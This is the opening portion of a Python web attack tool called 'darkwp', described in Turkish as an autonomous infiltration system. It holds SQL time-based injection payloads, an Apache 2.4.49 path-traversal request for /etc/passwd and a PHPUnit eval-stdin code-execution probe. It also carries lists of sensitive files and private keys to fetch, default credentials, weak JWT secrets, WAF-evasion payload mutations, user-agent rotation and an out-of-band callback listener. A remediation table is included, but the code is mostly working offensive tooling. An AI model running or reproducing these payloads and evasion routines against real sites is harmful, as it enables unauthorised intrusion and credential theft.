#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""darkwp v21.0 - Tam Otonom Sizma Sistemi | python darkwp.py -u link | --selftest"""
import argparse, json, re, socket, ssl, sys, time, shlex, subprocess, datetime, sqlite3, math, html
import urllib.request, urllib.error, urllib.parse, base64, hmac, hashlib, uuid, shutil, tempfile, gzip
import glob, importlib.util, http.server, threading, random, os
from concurrent.futures import ThreadPoolExecutor, as_completed
from html.parser import HTMLParser
from urllib.parse import urlparse, urljoin, urlencode, parse_qsl, urlsplit, urlunsplit, quote
from difflib import SequenceMatcher

AUTOINSTALL = not ("--no-autoinstall" in sys.argv)
if "--autoinstall" in sys.argv: AUTOINSTALL = True
if os.environ.get("DARKWP_AUTOINSTALL") == "1": AUTOINSTALL = True
elif os.environ.get("DARKWP_AUTOINSTALL") == "0": AUTOINSTALL = False
_PIP_LOCK = threading.Lock()
_PIP_TRIED = set()
def ensure_pkg(import_name, pip_name=None, timeout=90):
    try: __import__(import_name); return True
    except Exception: pass
    if not AUTOINSTALL: return False
    with _PIP_LOCK:
        if import_name in _PIP_TRIED: return False
        _PIP_TRIED.add(import_name)
    pip_name = pip_name or import_name
    try:
        print(f"  [autoinstall] {pip_name} kuruluyor...")
        subprocess.run([sys.executable,"-m","pip","install",pip_name],capture_output=True,text=True,timeout=timeout)
    except Exception:
        print(f"  [autoinstall] {pip_name} kurulamadi (internet/pip?)"); return False
    try: __import__(import_name); return True
    except Exception:
        print(f"  [autoinstall] {pip_name} kuruldu ama import edilemedi"); return False

ensure_pkg("requests")
try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    print("[!] requests yok ve kurulamadi. Kur: pip install requests"); sys.exit(1)

_QT_LOCK=threading.Lock()
STOP_EVENT=threading.Event()
class C:
    G="\033[92m"; R="\033[91m"; Y="\033[93m"; B="\033[94m"; M="\033[95m"
    CY="\033[96m"; W="\033[0m"; BOLD="\033[1m"
SEV_COLOR={"Critical":C.R+C.BOLD,"High":C.R,"Medium":C.Y,"Low":C.B,"Info":C.CY}
SCORE={"Critical":25,"High":15,"Medium":8,"Low":3,"Info":0}
ANSI=re.compile(r"\033\[[0-9;]*m")
UAS=["Mozilla/5.0 (Linux; Android 12) AppleWebKit/537.36 Chrome/120 Mobile Safari/537.36",
     "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/119 Safari/537.36",
     "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/121 Safari/537.36"]
SQL_ERRORS=["you have an error in your sql syntax","warning: mysql","unclosed quotation mark",
    "quoted string not properly terminated","sqlstate[","ora-01756","microsoft ole db",
    "odbc sql server driver","postgresql query failed","syntax error at or near",
    "sqlite3.operationalerror","sqlite error","mysql_fetch_array","pg_query()","division by zero"]
SQL_TIME=[("' OR SLEEP({t})-- -","MySQL"),("'||pg_sleep({t})--","PostgreSQL"),("';WAITFOR DELAY '0:0:{t}'--","MSSQL")]
MONGO_ERRS=["mongoerror","e11000","casterror","bson","objectid","unexpected token","json reader"]
PORTS={21:"FTP",22:"SSH",25:"SMTP",53:"DNS",80:"HTTP",110:"POP3",143:"IMAP",443:"HTTPS",445:"SMB",
       3306:"MySQL",3389:"RDP",5432:"PostgreSQL",6379:"Redis",8080:"HTTP-Alt",8443:"HTTPS-Alt",
       27017:"MongoDB",9200:"Elasticsearch",5900:"VNC",10000:"Webmin"}
PARAMS=["id","page","file","url","q","search","s","query","lang","cat","category","product","item","view",
    "action","type","name","user","username","email","token","key","api","debug","test","path","dir",
    "template","redirect","next","return","callback","format","output","mode","cmd","exec","include",
    "load","read","data","json","xml","ref","src","img","image","link","go","do","func","method","option",
    "sort","order","filter","limit","offset","start","count","num","p","pg","pid","uid","nid","eid","aid",
    "cid","host","site","feed","proxy","domain","video","doc","report","download","export","import","locale"]
PATHS=["/.env","/.env.local","/.env.prod","/.env.dev","/.git/HEAD","/.git/config","/.svn/entries","/.hg/",
    "/.htaccess","/config.php.bak","/wp-config.php.bak","/index.php~","/index.php.bak","/backup.zip",
    "/backup.sql","/dump.sql","/db.sql","/www.zip","/site.zip","/backup.tar.gz","/phpinfo.php","/server-status",
    "/admin","/admin.php","/administrator","/wp-admin","/wp-login.php","/login","/signin","/phpmyadmin","/pma",
    "/api","/api/v1","/api/v2","/v1","/v2","/swagger.json","/swagger","/api-docs","/docs","/graphql","/graphiql",
    "/.DS_Store","/composer.json","/package.json","/config.js","/app.js","/web.config","/crossdomain.xml",
    "/Dockerfile","/docker-compose.yml","/id_rsa","/.ssh/id_rsa","/server.key","/error.log","/access.log",
    "/debug.log","/actuator","/actuator/env","/actuator/heapdump","/actuator/health","/actuator/beans",
    "/actuator/mappings","/metrics","/health","/env","/info","/robots.txt","/sitemap.xml","/.well-known/security.txt",
    "/uploads/","/files/","/backup/","/images/","/console","/manager","/admin/login","/user/login","/account",
    "/.gitignore","/CHANGELOG.md","/README.md","/VERSION","/version","/status","/trace","/heapdump","/jolokia"]
HIGH_FILES={"/backup.zip","/db.sql","/dump.sql","/phpinfo.php","/.DS_Store","/actuator/env","/Dockerfile",
    "/docker-compose.yml","/id_rsa","/.ssh/id_rsa","/server.key","/actuator/heapdump","/heapdump","/jolokia","/.git/config"}
DEFAULT_CREDS=[("admin","admin"),("admin","password"),("admin","123456"),("admin","admin123"),("admin","admin@123"),
    ("admin","password123"),("administrator","administrator"),("root","root"),("root","toor"),("test","test"),
    ("user","user"),("admin","12345"),("admin","qwerty"),("admin","letmein")]
JWT_SECRETS=["secret","password","123456","jwt","key","changeme","supersecret","test","admin","s3cr3t","token"]
TAKEOVER_SIGNS=["there isn't a github pages site here","nosuchbucket","the specified bucket does not exist",
    "no such app","there is no app configured","unrecognized domain","project not found","repository not found",
    "fastly error: unknown domain","deprecated site"]
TAKEOVER_CNAMES=["github.io","githubusercontent.com","herokuapp.com","s3.amazonaws.com","cloudfront.net",
    "azurewebsites.net","wordpress.com","fastly.net","surge.sh","netlify.app","pantheon.io","readme.io"]
EMBEDDED_TEMPLATES=[
 {"id":"apache-41773","name":"Apache 2.4.49 Path Traversal","severity":"High","category":"CVE",
  "requests":[{"method":"GET","path":"/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd","match":{"status":[200],"contains":["root:x:0:0:"]}}]},
 {"id":"phpunit-eval-stdin","name":"PHPUnit eval-stdin.php RCE","severity":"Critical","category":"CVE",
  "requests":[{"method":"POST","path":"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
               "data":"<?php echo 'darkwp_ok'; ?>","match":{"status":[200],"contains":["darkwp_ok"]}}]},
 {"id":"spring-actuator-env","name":"Spring Boot Actuator env","severity":"High","category":"CVE",
  "requests":[{"method":"GET","path":"/actuator/env","match":{"status":[200],"contains":["java.version"]}}]},
 {"id":"solr-info","name":"Apache Solr admin info","severity":"Low","category":"Recon",
  "requests":[{"method":"GET","path":"/solr/admin/info/system?wt=json","match":{"status":[200],"contains":["\"lucene\""]}}]},
]
REMEDIATION={"SQLi":"Parametreli sorgu/prepared statement; ORM; girdi tip dogrulamasi.",
 "XSS":"Context-aware cikti kacisi; guclu CSP; HttpOnly cookie.","Headers":"HSTS, CSP, X-Frame-Options, X-Content-Type-Options, Referrer-Policy ekleyin.",
 "Cookies":"Cookie'lere Secure/HttpOnly/SameSite ekleyin.","CORS":"ACAO'yu guvenilir alan adlariyla sinirlayin.",
 "RCE":"Kullanici girdisini shell'e vermeyin; whitelist; escapeshellarg.","LFI":"Dosya adini whitelist; open_basedir; ../ filtre.",
 "SSRF":"URL whitelist + ic IP/metadata blokla.","Redirect":"Yonlendirme hedeflerini whitelist.","SSTI":"Sablon girdisini sandbox; kullanici kontrolu kaldir.",
 "XXE":"Harici entity/DTD kapat.","NoSQL":"Tip zorlamali dogrulama; $ operator engelle.","IDOR":"Ownership kontrolu; UUID.",
 "JWT":"Guclu secret; alg dogrula; exp zorunlu.","Auth":"Varsayilan sifre degistir; MFA; rate limit.","Takeover":"Kullanilmayan CNAME kaldir.",
 "CRLF":"Satir sonu karakterlerini temizle.","Cache":"Unkeyed header'lari cache key'e ekle.","Files":"Hassas dosyalari webroot'tan kaldir.",
 "Pivot":"DB erisimini kisitla, guclu sifre, firewall.","Info":"Surum ifsasini azalt.","WP":"Eklenti/tema guncelle; xmlrpc kisitla.",
 "TLS":"Guncel TLS + gecerli sertifika.","Methods":"Gereksiz metotlari kapat.","API":"Introspection/schema erisimini kisitla; alan dogrula.",
 "Client":"Istemci tarafi girdiyi sanitize et; guvenli deserialize.","PostExploit":"Servisleri auth + izole ag.","Default":"Varsayilanlari degistir.",
 "Recon":"Gereksiz acik uclari azalt."}

class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self,req,fp,code,msg,headers,newurl): return None
class _NoJitter:
    def __init__(self,bus): self.bus=bus
    def __enter__(self):
        with self.bus._lock: self.bus._nojitter+=1
    def __exit__(self,*a):
        with self.bus._lock: self.bus._nojitter=max(0,self.bus._nojitter-1)
def clean(t): t=re.sub(r"<[^>]+>"," ",t or ""); return re.sub(r"\s+"," ",t).strip()
def is_sql_error(t): tl=t.lower(); return any(e in tl for e in SQL_ERRORS)
def ratio(a,b): return SequenceMatcher(None,a,b).ratio()
def parse_env(t):
    d={}
    for line in t.splitlines():
        line=line.strip()
        if line and not line.startswith("#") and "=" in line:
            k,v=line.split("=",1); d[k.strip()]=v.strip()
    return d
def b64d(s):
    s=s+"="*(-len(s)%4)
    try: return base64.urlsafe_b64decode(s).decode("utf-8","ignore")
    except Exception: return ""
def get_cnames(host):
    out=[]
    try: _,aliases,_=socket.gethostbyname_ex(host); out+=aliases
    except Exception: pass
    for exe in ("dig","nslookup"):
        path=shutil.which(exe)
        if not path: continue
        try:
            r=subprocess.run([path,"+short","CNAME",host],capture_output=True,text=True,timeout=8).stdout if exe=="dig" else subprocess.run([path,"-type=CNAME",host],capture_output=True,text=True,timeout=8).stdout
            for line in r.splitlines():
                line=line.strip().rstrip(".").split()[-1] if line.strip() else ""
                if line and line.lower()!=host.lower(): out.append(line.lower())
            break
        except Exception: pass
    return out
def load_wordlist():
    wl=list(PATHS)
    for p in ("wordlists/dirs.txt","wordlists/common.txt"):
        if os.path.exists(p):
            try:
                with open(p,encoding="utf-8",errors="ignore") as f:
                    for line in f:
                        line=line.strip()
                        if line and not line.startswith("#"): wl.append(line if line.startswith("/") else "/"+line)
            except Exception: pass
    return list(dict.fromkeys(wl))
def tamper_variants(payload):
    vs=[payload]
    if " " in payload:
        vs.append(payload.replace(" ","/**/")); vs.append(payload.replace(" ","\t"))
    return list(dict.fromkeys(vs))
def inject(http,point,param,payload,allow_redirects=True):
    data=dict(point["data"]); data[param]=payload
    if point["method"].upper()=="GET": return http.request(point["url"],"GET",params=data,allow_redirects=allow_redirects)
    return http.request(point["url"],"POST",data=data,allow_redirects=allow_redirects)
def baseline_time(http,bus,point,param):
    if getattr(bus,"oracle",None): return bus.oracle.baseline_time(point,param)
    with _NoJitter(bus):
        t0=time.time(); inject(http,point,param,point["data"][param]); return max(time.time()-t0,0.05)
def inject_waf(http,point,param,payload,bus):
    r=inject(http,point,param,payload)
    if r and r.status_code==403:
        for v in tamper_variants(payload)[1:]:
            r2=inject(http,point,param,v)
            if r2 and r2.status_code!=403: return r2,v
    return r,payload
def cvss_estimate(sev,exploited,confidence):
    base={"Critical":9.3,"High":8.0,"Medium":5.8,"Low":3.1,"Info":0.0}.get(sev,5.0)
    if not exploited: base-=0.5
    if confidence=="olası": base-=0.7
    return round(max(0.0,min(10.0,base)),1)
def remed(cat): return REMEDIATION.get(cat,REMEDIATION["Default"])
def load_qtable(p):
    try:
        with open(p) as f: return json.load(f)
    except Exception: return {}
def save_qtable(q,p):
    try:
        with _QT_LOCK:
            with open(p,"w") as f: json.dump(q,f,indent=2)
    except Exception: pass

class Resp:
    def __init__(self,status,text,headers,url,cookies=None):
        self.status_code=status; self.text=text; self.headers=headers; self.url=url; self.cookies=cookies or []
    def json(self):
        return json.loads(self.text)

class _OOBHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self): self._r()
    def do_POST(self): self._r()
    def _r(self):
        tok=self.path.strip("/").split("/")[0].split("?")[0]
        with self.server.oob._lock:
            self.server.oob.hits.setdefault(tok,[]).append({"path":self.path,"ip":self.client_address[0]})
        self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def log_message(self,*a): pass
class OOB:
    def __init__(self,base=None,interactsh=False):
        self.base=base; self.hits={}; self.srv=None; self.proc=None; self._lines=[]; self._lock=threading.Lock(); self._domain=None
        if not self.base and interactsh: self._try_interactsh()
        if not self.base:
            try:
                self.srv=http.server.ThreadingHTTPServer(("0.0.0.0",0),_OOBHandler); self.srv.oob=self
                self.base="http://%s:%d"%(self._ip(),self.srv.server_address[1])
                threading.Thread(target=self.srv.serve_forever,daemon=True).start()
            except Exception: self.base=None
    def _try_interactsh(self):
        exe=shutil.which("interactsh-client")
        if not exe: return
        try:
            self.proc=subprocess.Popen([exe,"-json","-silent"],stdout=subprocess.PIPE,stderr=subprocess.DEVNULL,text=True)
            def reader():
                try:
                    for line in self.proc.stdout:
                        with self._lock: self._lines.append(line)
                        m=re.search(r'"domain"\s*:\s*"([^"]+)"',line)
                        if m and not self._domain: self._domain=m.group(1)
                except Exception: pass
            threading.Thread(target=reader,daemon=True).start()
            deadline=time.time()+6
            while time.time()<deadline and not self._domain: time.sleep(0.2)
            if self._domain: self.base="http://"+self._domain
            else:
                try: self.proc.terminate()
                except Exception: pass
                self.proc=None
        except Exception:
            if getattr(self,"proc",None):
                try: self.proc.terminate()
                except Exception: pass
            self.proc=None
    def _ip(self):
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.connect(("8.8.8.8",80)); ip=s.getsockname()[0]; s.close(); return ip
        except Exception: return "127.0.0.1"
    def token(self): return uuid.uuid4().hex[:12]
    def url(self,tok): return (self.base.rstrip("/")+"/"+tok) if self.base else None
    def got(self,tok):
        local={"127.0.0.1","::1"}
        try: local.add(self._ip())
        except Exception: pass
        try: local.add(socket.gethostbyname(socket.gethostname()))
        except Exception: pass
        with self._lock:
            hs=self.hits.get(tok,[])
            if hs:
                return any(((h.get("ip") or "") not in local) for h in hs)
            return any(tok in line for line in self._lines)
    def stop(self):
        if self.srv:
            try: self.srv.shutdown()
            except Exception: pass
        if self.proc:
            try: self.proc.terminate()
            except Exception: pass

# --- v25: Playwright/Termux otomatik ortam (chromium+node bul, platform=linux yamasi) ---
def _dwp_find_chromium():
    import os, shutil
    for v in (os.environ.get("DARKWP_CHROMIUM"), "chromium-browser", "chromium", "google-chrome", "chrome"):
        if not v: continue
        if os.path.sep in v:
            if os.path.exists(v): return v
        else:
            q = shutil.which(v)
            if q: return q
    return None

def _dwp_prep_playwright_env():
    import os, shutil
    try:
        if not os.environ.get("PLAYWRIGHT_NODEJS_PATH"):
            n = shutil.which("node")
            if n: os.environ["PLAYWRIGHT_NODEJS_PATH"] = n
        if not os.environ.get("NODE_OPTIONS"):
            fx = os.path.expanduser("~/pwfix.cjs")
            if os.path.exists(fx): os.environ["NODE_OPTIONS"] = "--require " + fx
    except Exception:
        pass
    return _dwp_find_chromium()

class BrowserEngine:
    def __init__(self,headless=True):
        self.kind=None; self._pw=None; self._browser=None; self.driver=None
        try:
            _exe=_dwp_prep_playwright_env()
            from playwright.sync_api import sync_playwright
            self._pw=sync_playwright().start()
            _kw={"headless":headless,"args":["--no-sandbox","--disable-gpu","--disable-dev-shm-usage"]}
            if _exe: _kw["executable_path"]=_exe
            try:
                self._browser=self._pw.chromium.launch(**_kw); self.kind="playwright"; return
            except Exception:
                try: self._pw.stop()
                except Exception: pass
                self._pw=None
        except Exception: pass
        try:
            from selenium import webdriver
            from selenium.webdriver.chrome.options import Options
            o=Options()
            for a in ("--headless=new","--no-sandbox","--disable-gpu","--disable-dev-shm-usage"): o.add_argument(a)
            self.driver=webdriver.Chrome(options=o); self.kind="selenium"; return
        except Exception: pass
        try:
            from selenium import webdriver
            from selenium.webdriver.firefox.options import Options
            o=Options(); o.add_argument("--headless"); self.driver=webdriver.Firefox(options=o); self.kind="selenium-ff"; return
        except Exception: pass
    def _pw_page(self,url,wait=1.5):
        page=self._browser.new_page()
        try: page.goto(url,timeout=15000,wait_until="domcontentloaded")
        except Exception: pass
        try: page.wait_for_timeout(int(wait*1000))
        except Exception: pass
        return page
    def check_marker(self,url):
        if not self.kind: return None
        if self.kind=="playwright":
            page=None
            try:
                page=self._pw_page(url)
                try: v=page.evaluate("window.__dwp_xss||0")
                except Exception: v=0
                src=page.content()
                return "executed" if v else ("dom" if "window.__dwp_xss" in src else None)
            except Exception: return None
            finally:
                if page is not None:
                    try: page.close()
                    except Exception: pass
        try:
            self.driver.get(url); time.sleep(1.0)
            try: v=self.driver.execute_script("return window.__dwp_xss||0")
            except Exception: v=0
            return "executed" if v else ("dom" if "window.__dwp_xss" in self.driver.page_source else None)
        except Exception: return None
    def crawl_network(self,url):
        res={"requests":[],"storage":{}}
        if self.kind!="playwright" or not self._browser: return res
        page=None
        try:
            page=self._browser.new_page()
            page.on("request", lambda r: res["requests"].append(r.url))
            try: page.goto(url,timeout=15000,wait_until="networkidle")
            except Exception: pass
            try: res["storage"]=page.evaluate("()=>Object.assign({},window.localStorage)")
            except Exception: pass
        except Exception: pass
        finally:
            if page is not None:
                try: page.close()
                except Exception: pass
        return res
    def flow(self,url):
        res={"requests":[],"storage":{},"after_url":None}
        if self.kind!="playwright" or not self._browser: return res
        page=None
        try:
            page=self._browser.new_page()
            page.on("request", lambda r: res["requests"].append(r.url))
            try: page.goto(url,timeout=15000,wait_until="domcontentloaded")
            except Exception: pass
            page.wait_for_timeout(1000)
            try:
                for f in page.query_selector_all("form")[:3]:
                    for inp in f.query_selector_all("input,textarea"):
                        t=(inp.get_attribute("type") or "text").lower()
                        if t in ("text","email","search","url","tel"):
                            try: inp.fill("dwp"+uuid.uuid4().hex[:6])
                            except Exception: pass
                    btn=f.query_selector("button, input[type=submit]")
                    if btn:
                        try: btn.click(timeout=3000); page.wait_for_timeout(800)
                        except Exception: pass
            except Exception: pass
            try: res["storage"]=page.evaluate("()=>Object.assign({},window.localStorage)")
            except Exception: pass
            res["after_url"]=page.url
        except Exception: pass
        finally:
            if page is not None:
                try: page.close()
                except Exception: pass
        return res
    def check_proto(self,url):
        if self.kind!="playwright" or not self._browser: return False
        page=None
        try:
            page=self._browser.new_page()
            try: page.goto(url,timeout=15000,wait_until="domcontentloaded")
            except Exception: pass
            page.wait_for_timeout(1200)
            v=page.evaluate("()=>{try{return ({}).dp||window.__dp||null}catch(e){return null}}")
            return bool(v)
        except Exception: return False
        finally:
            if page is not None:
                try: page.close()
                except Exception: pass
    def screenshot(self,url,path):
        if not self.kind: return None
        if self.kind=="playwright":
            page=None
            try:
                page=self._pw_page(url); page.screenshot(path=path); return path
            except Exception: return None
            finally:
                if page is not None:
                    try: page.close()
                    except Exception: pass
        try:
            self.driver.get(url); time.sleep(1.0); self.driver.save_screenshot(path); return path
        except Exception: return None
    def close(self):
        try:
            if self.kind=="playwright" and self._browser: self._browser.close()
            if self._pw:
                try: self._pw.stop()
                except Exception: pass
            elif self.driver: self.driver.quit()
        except Exception: pass

_SECRET_KEYS=("PASS","SECRET","KEY","TOKEN","PASSWORD","APIKEY","API_KEY")
def mask_secrets(text):
    try:
        t=str(text)
        for k in _SECRET_KEYS:
            t=re.sub(r'('+k+r'[A-Z_]*\s*[=:]\s*)([^\s,;\n]{2,})', r'\1***REDACTED***', t, flags=re.I)
        return t
    except Exception:
        return text

def _chmod_private(path):
    try: os.chmod(path, 0o600)
    except Exception: pass

def _collect_cookies(bus):
    out=[]
    try:
        h=getattr(bus,"http",None)
        if h is not None and getattr(h,"_shared_cookies",None) is not None:
            for c in h._shared_cookies:
                out.append({"name":c.name,"value":c.value,"domain":c.domain,
                            "path":c.path,"secure":bool(getattr(c,"secure",False))})
    except Exception: pass
    return out

class Bus:
    def __init__(self,cfg):
        self.target=cfg["target"]; u=urlparse(self.target)
        self.host=u.netloc; self.domain=u.hostname or u.netloc
        self.threads=max(1, min(200, int(cfg["threads"]))); self.timeout=cfg["timeout"]; self.max_pages=cfg["max_pages"]
        self.depth=cfg["depth"]; self.max_points=cfg["max_points"]; self.logpath=cfg["logpath"]
        self.max_requests=cfg["max_requests"]; self.jitter=cfg["jitter"]; self.proxy=cfg["proxy"]
        self.oob=cfg["oob"]; self.webhook=cfg["webhook"]; self.custom_headers=cfg.get("headers",{})
        self.exclude=cfg.get("exclude"); self.resume_loaded=False; self.epss=cfg.get("epss",False)
        ms=cfg.get("max_seconds",0); self.deadline=(time.time()+ms) if ms else None
        self.browser=None; self.oracle=None; self.req_count=0; self._budget_warned=False; self.deep_ran=False; self._throttle=0.0
        self._nojitter=0
        self._req_lock=threading.Lock(); self._lock=threading.RLock()
        self.data={"tech":[],"waf":None,"open_ports":[],"subdomains":set(),"secrets":{},"creds":[],
                   "authenticated":False,"soft404_len":0,"stats":{},"qtable":cfg.get("qtable",{}),
                   "oob_pending":[],"shots":[],"lfi_hits":[],"coverage":{"agents":set(),"techniques":set()}}
        self.links=set(); self.points=[]; self._pkeys=set(); self.login_forms=[]
        self.candidates=[]; self._ckeys=set(); self.findings=[]; self._finding_keys=set()
        self.errors=[]; self.old_keys=set()
    def log(self,msg):
        msg=mask_secrets(msg)
        print(msg)
        try:
            with self._lock:
                _c=ANSI.sub("",msg)
                with open(self.logpath,"a",encoding="utf-8") as f: f.write(_c+"\n")
                try:
                    _t=getattr(self,"traces",None)
                    if _t is None:
                        _t=[]; self.traces=_t
                    _t.append(_c)
                    if len(_t)>5000: del _t[:1000]
                except Exception: pass
        except Exception: pass
    def search_traces(self,q,limit=50):
        """Onceki log/activity satirlarinda anahtar kelime aramasi (bloodhound-tarz)."""
        q=(q or "").lower(); out=[]
        try:
            for t in (getattr(self,"traces",None) or []):
                if q in t.lower(): out.append(t)
        except Exception: pass
        return out[-limit:]
    def log_error(self,who,e):
        key=(who,str(e))
        with self._lock:
            self.errors.append(key)
            if getattr(self,"_last_err",None)==key:
                self._err_repeat=getattr(self,"_err_repeat",0)+1; return
            prev=getattr(self,"_err_repeat",0)
            self._last_err=key; self._err_repeat=0
        if prev>0:
            self.log(f"  {C.Y}[HATA:{who}]{C.W} onceki hata {prev} kez daha tekrarlandi")
        self.log(f"  {C.Y}[HATA:{who}]{C.W} {e}")
    def in_scope(self,url):
        u = urlparse(url)
        if u.netloc and u.netloc != self.host: return False
        if self.exclude and re.search(self.exclude,url): return False
        return True
    def stopping(self):
        if STOP_EVENT.is_set(): return True
        if self.deadline and time.time() > self.deadline: return True
        return False
    def add_link(self,u):
        try:
            if isinstance(u, str) and "#" in u:
                _sp=urlsplit(u); u=urlunsplit((_sp.scheme,_sp.netloc,_sp.path,_sp.query,""))
        except Exception:
            pass
        if len(self.links) < getattr(self,"max_links",5000):
            self.links.add(u); return True
        if not getattr(self,"_links_warned",False):
            self._links_warned=True; self.log("  [!] link limiti (5000) doldu -> yeni linkler eklenmiyor")
        return False
    def add_finding(self,name,sev,url="",detail="",evidence="",exploited=False,how="",category="",confidence="",verification=None):
        if verification and not confidence:
            confidence = "kesin" if len(verification) >= 2 else "olası"
        if not confidence:
            confidence = "olası" if evidence else "spekülatif"
        key=(name,url,detail,(evidence or "")[:100])
        with self._lock:
            if key in self._finding_keys: return None
            self._finding_keys.add(key)
            f={"name":name,"severity":sev,"url":url,"detail":detail,"evidence":(evidence or "")[:600],"exploited":exploited,
               "how":how,"category":category,"confidence":confidence,"remediation":remed(category),
               "cvss":cvss_estimate(sev,exploited,confidence),"epss":None,"agent":getattr(self,"current_agent",""),"verification":list(verification or []),"verified":bool(evidence) or bool(verification)}
            self.findings.append(f)
        col=SEV_COLOR.get(sev,C.W); mark="EXPLOITED" if exploited else sev.upper()
        self.log(f"  {col}[{mark}]{C.W} {name}"+(f" {C.CY}-> {url}{C.W}" if url else ""))
        return f
    def add_candidate(self,c):
        key=json.dumps({k:v for k,v in c.items() if k!="score"},sort_keys=True,default=str)
        with self._lock:
            if key in self._ckeys: return
            self._ckeys.add(key); self.candidates.append(c)
            self.data["coverage"]["techniques"].add(c["type"])
        self.log(f"  {C.M}[ADAY]{C.W} {c['type']} @ {c.get('url')}"+(f" ({c.get('param')})" if c.get("param") else ""))
    def add_point(self,ep,method,data):
        with self._lock:
            key=(ep,method,tuple(sorted(data.keys())))
            if key in self._pkeys: return
            self._pkeys.add(key); self.points.append({"url":ep,"method":method,"data":data})
    def curl(self,point,param,payload):
        data=dict(point["data"]); data[param]=payload
        if point["method"].upper()=="GET": return "curl -sk "+shlex.quote(point["url"]+"?"+urlencode(data))
        return "curl -sk -X POST %s -d %s"%(shlex.quote(point["url"]),shlex.quote(urlencode(data)))
    def qstate(self):
        keys=[x.split("=")[0].lower() for x in self.data.get("tech",[])]
        base="+".join(sorted(set(keys))[:2]) if keys else "generic"
        return base+("|waf" if self.data.get("waf") else "|nowaf")
    def weight(self,t):
        q=self.data.get("qtable",{}).get(self.qstate(),{}).get(t,0.5)
        return max(0.4,min(3.0,0.5+q*2.0))
    def qupdate(self,t,reward):
        with _QT_LOCK:
            qt=self.data.setdefault("qtable",{}); st=qt.setdefault(self.qstate(),{})
            old=st.get(t,0.5); st[t]=round(old+0.3*(reward-old),4)
    def bump(self,t,ok):
        with self._lock:
            st=self.data["stats"].setdefault(t,{"plays":0,"wins":0}); st["plays"]+=1
            if ok: st["wins"]+=1
    def load_resume(self,st):
        self.links=set(st.get("links",[]) or [])
        self.points=st.get("points",[]) or []
        self._pkeys=set((p["url"],p["method"],tuple(sorted(p["data"].keys()))) for p in self.points)
        self.login_forms=st.get("login_forms",[]) or []
        self.candidates=st.get("candidates",[]) or []
        self._ckeys=set(json.dumps({k:v for k,v in c.items() if k!="score"},sort_keys=True,default=str) for c in self.candidates)
        for f in (st.get("findings",[]) or []):
            if isinstance(f,dict):
                self.findings.append(f); self._finding_keys.add((f.get("name"),f.get("url"),f.get("detail"),(f.get("evidence") or "")[:100]))
        d=st.get("data",{}) or {}
        for k in ("secrets","creds","authenticated","lfi_hits","oob_pending","shots","soft404_len","open_ports","tech","waf","qtable","stats"):
            if k in d: self.data[k]=d[k]
        if "subdomains" in d: self.data["subdomains"]=set(d["subdomains"])
        cov=st.get("coverage") or d.get("coverage")
        if cov:
            try:
                self.data["coverage"]["agents"]=set(cov.get("agents",[]) or [])
                self.data["coverage"]["techniques"]=set(cov.get("techniques",[]) or [])
            except Exception: pass
        self._pending_cookies=st.get("cookies",[]) or []
        self.resume_loaded=True

class Oracle:
    def __init__(self,http): self.http=http; self.cache={}
    def baseline_time(self,point,param):
        key=(point["url"],point["method"],param)
        if key in self.cache: return self.cache[key]
        with _NoJitter(self.http.bus):
            ts=[]
            for _ in range(3):
                t0=time.time()
                _r=inject(self.http,point,param,point["data"][param])
                if _r is not None: ts.append(time.time()-t0)
        if not ts: self.cache[key]=0.8; return 0.8
        ts.sort(); med=max(ts[len(ts)//2],0.05); self.cache[key]=med; return med

class ProxyPool:
    def __init__(self, proxies):
        self.proxies = [p for p in proxies if p]
        self.i = 0
        self._lock = threading.Lock()
    def next(self):
        with self._lock:
            if not self.proxies: return None
            p = self.proxies[self.i % len(self.proxies)]
            self.i += 1
            return p
    def mark_bad(self):
        with self._lock:
            self.i += 1


class Http:
    def __init__(self,bus,timeout):
        self.bus=bus; self.timeout=timeout; self.use_urllib=False; self._fail=0
        self._tls=threading.local(); self._cookie_lock=threading.Lock()
        try: self._shared_cookies=requests.cookies.RequestsCookieJar()
        except Exception: self._shared_cookies=None
        self.proxies={"http":bus.proxy,"https":bus.proxy} if bus.proxy else None
    def _sess(self):
        s=getattr(self._tls,"s",None)
        if s is None:
            s=requests.Session(); self._tls.s=s
        if self._shared_cookies is not None:
            try:
                with self._cookie_lock: s.cookies.update(self._shared_cookies)
            except Exception: pass
        return s
    def request(self,url,method="GET",params=None,data=None,headers=None,allow_redirects=True,timeout=None,files=None,anon=False):
        if STOP_EVENT.is_set(): return None
        with self.bus._req_lock:
            self.bus.req_count+=1
            over=bool(self.bus.max_requests and self.bus.req_count>self.bus.max_requests)
        if over:
            if not self.bus._budget_warned: self.bus._budget_warned=True; self.bus.log("  [~] Istek butcesi doldu")
            return None
        with self.bus._lock:
            nojit = getattr(self.bus,"_nojitter",0)
            throttle = self.bus._throttle
            cool = getattr(self.bus,"_cool_until",0.0)
            mi = getattr(self.bus,"min_interval",0.0)
            _now = time.time()
            _nxt = getattr(self.bus,"_next_req_at",0.0)
            wait_mi = 0.0
            if mi and not nojit:
                if _now < _nxt: wait_mi = _nxt - _now
                self.bus._next_req_at = max(_now, _nxt) + mi
        if cool and not nojit:
            _w = cool - time.time()
            if _w > 0: time.sleep(min(_w, 15))
        if self.bus.jitter and not nojit: time.sleep(random.uniform(0,self.bus.jitter))
        if throttle>0: time.sleep(random.uniform(0,throttle))
        if wait_mi > 0: time.sleep(wait_mi)
        hdrs={"User-Agent":random.choice(UAS)}
        if (not anon) and self.bus.custom_headers: hdrs.update(self.bus.custom_headers)
        if headers: hdrs.update(headers)
        try:
            if "Accept" not in hdrs: hdrs["Accept"]=random.choice(["text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8","application/json, text/plain, */*","*/*"])
            if "Accept-Language" not in hdrs: hdrs["Accept-Language"]=random.choice(["tr-TR,tr;q=0.9,en;q=0.8","en-US,en;q=0.9","tr,en;q=0.8"])
            if "Connection" not in hdrs: hdrs["Connection"]="keep-alive"
